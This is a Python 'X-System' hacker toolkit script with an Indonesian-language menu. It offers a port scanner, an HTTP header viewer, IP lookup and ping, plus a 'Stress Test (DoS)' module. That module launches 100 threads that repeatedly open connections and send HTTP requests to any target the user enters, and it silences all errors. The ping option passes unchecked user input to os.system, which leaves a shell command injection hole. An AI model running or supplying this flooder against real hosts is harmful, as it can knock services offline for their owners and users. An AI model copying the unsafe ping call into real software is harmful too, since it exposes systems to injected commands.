import sys
import socket
import requests
import threading
import time
import os
from colorama import Fore, Style, init

# Inisialisasi Warna X-System
init(autoreset=True)
R = Fore.RED
G = Fore.GREEN
C = Fore.CYAN
Y = Fore.YELLOW
W = Fore.WHITE
B = Style.BRIGHT

def clear_screen():
    os.system('cls' if os.name == 'nt' else 'clear')

def banner():
    clear_screen()
    print(f"{B}{R}██╗  ██╗     ████████╗██████╗  ██████╗ ██╗     ")
    print(f"{B}{R}╚██╗██╔╝     ╚══██╔══╝██╔══██╗██╔═══██╗██║     ")
    print(f"{B}{R} ╚███╔╝█████╗   ██║   ██║  ██║██║   ██║██║     ")
    print(f"{B}{R} ██╔██╗╚════╝   ██║   ██║  ██║██║   ██║██║     ")
    print(f"{B}{R}██╔╝ ██╗        ██║   ██████╔╝╚██████╔╝███████╗")
    print(f"{B}{R}╚═╝  ╚═╝        ╚═╝   ╚═════╝  ╚═════╝ ╚══════╝")
    print(f"{B}{W}   [ X-SYSTEM ULTIMATE TOOLKIT v.3092 ]      ")
    print(f"{B}{W}      Dev: Naszx❤ | Status: {R}UNLEASHED    ")
    print(f"{B}{R}===============================================\n")

# --- FITUR 1: PORT SCANNER ---
def port_scanner():
    print(f"\n{B}{Y}[*] MODULE: PORT SCANNER ACTIVATED")
    target = input(f"{B}{C}Target IP/Domain > {W}")
    try:
        target_ip = socket.gethostbyname(target)
        print(f"{B}{W}Target IP: {target_ip}")
        print(f"{B}{W}Scanning common ports (21-3306)...")
        
        ports = [21, 22, 23, 25, 53, 80, 110, 443, 8080, 3306]
        
        for port in ports:
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.settimeout(0.5)
            result = sock.connect_ex((target_ip, port))
            if result == 0:
                print(f"{B}{G}[OPEN]   Port {port}: OPEN")
            sock.close()
    except:
        print(f"{B}{R}[!] Error resolving target.")

# --- FITUR 2: HTTP HEADERS ---
def header_inspector():
    print(f"\n{B}{Y}[*] MODULE: HTTP HEADER INSPECTOR")
    url = input(f"{B}{C}Target URL (start with http://) > {W}")
    try:
        response = requests.get(url, timeout=5)
        print(f"\n{B}{G}[SUCCESS] Headers Retrieved:\n")
        for key, value in response.headers.items():
            print(f"{B}{C}{key}: {W}{value}")
    except Exception as e:
        print(f"{B}{R}[!] Connection Error.")

# --- FITUR 3: NETWORK INFO ---
def my_ip_info():
    print(f"\n{B}{Y}[*] MODULE: LOCAL NETWORK INFO")
    hostname = socket.gethostname()
    local_ip = socket.gethostbyname(hostname)
    print(f"{B}{W}Hostname : {C}{hostname}")
    print(f"{B}{W}Local IP : {G}{local_ip}")
    try:
        pub_ip = requests.get('https://api.ipify.org').text
        print(f"{B}{W}Public IP: {R}{pub_ip}")
    except:
        print(f"{B}{R}[!] Failed to get Public IP")

# --- FITUR 4: STRESS TEST (BENCHMARK) ---
def stress_test():
    print(f"\n{B}{Y}[*] MODULE: SERVER STRESS TEST (HAMMER)")
    print(f"{B}{R}[!] WARNING: GUNAKAN HANYA DI SERVER MILIK SENDIRI!")
    
    target = input(f"{B}{C}Target IP/Domain > {W}")
    try:
        port = int(input(f"{B}{C}Target Port (Default 80) > {W}"))
    except:
        port = 80
        
    try:
        target_ip = socket.gethostbyname(target)
    except:
        print(f"{B}{R}[!] Hostname Invalid.")
        return

    # THREAD LIMIT BIAR HP GAK MELEDAK
    MAX_THREADS = 100 
    print(f"\n{B}{Y}[*] LOADED {MAX_THREADS} THREADS AIMING AT {target_ip}...")
    time.sleep(1)

    stop_event = threading.Event()

    def attack(ip, p, stop):
        while not stop.is_set():
            try:
                s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                s.settimeout(1)
                s.connect((ip, p))
                s.sendto(("GET /" + target + " HTTP/1.1\r\n").encode('ascii'), (ip, p))
                s.sendto(("Host: " + target_ip + "\r\n\r\n").encode('ascii'), (ip, p))
                s.close()
                # print(f"{G}HIT! 🔥", end="\r") # Uncomment kalo mau liat spam text
            except:
                pass # Silent mode biar cepet

    threads = []
    for i in range(MAX_THREADS):
        t = threading.Thread(target=attack, args=(target_ip, port, stop_event))
        t.daemon = True
        t.start()
        threads.append(t)

    print(f"{B}{G}[!] ATTACK STARTED! BENCHMARKING SERVER STABILITY...")
    print(f"{B}{R}[!] PRESS CTRL+C TO STOP!")
    
    try:
        while True:
            time.sleep(0.1)
    except KeyboardInterrupt:
        print(f"\n{B}{R}[STOP] Stopping threads...")
        stop_event.set()

# --- MAIN MENU ---
def main():
    while True:
        banner()
        print(f"{B}{W}[1] {C}Port Scanner      {B}{W}[2] {C}HTTP Header Check")
        print(f"{B}{W}[3] {C}My Network Info   {B}{W}[4] {C}Ping Target")
        print(f"{B}{W}[5] {R}Stress Test (DoS) {B}{W}[0] {R}EXIT")
        
        choice = input(f"\n{B}{R}root@X-System:~# {W}")
        
        if choice == '1': port_scanner()
        elif choice == '2': header_inspector()
        elif choice == '3': my_ip_info()
        elif choice == '4':
            targ = input(f"\n{B}{C}Target > {W}")
            os.system(f"ping -c 3 {targ}")
        elif choice == '5': stress_test()
        elif choice == '0':
            print(f"\n{B}{R}LOGGING OUT... BYE NOOB. 💀")
            sys.exit()
        else:
            print(f"{B}{R}WRONG INPUT!")
        
        input(f"\n{B}{W}[ ENTER TO RETURN MENU ]")

if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        print(f"\n{B}{R}FORCE EXIT.")
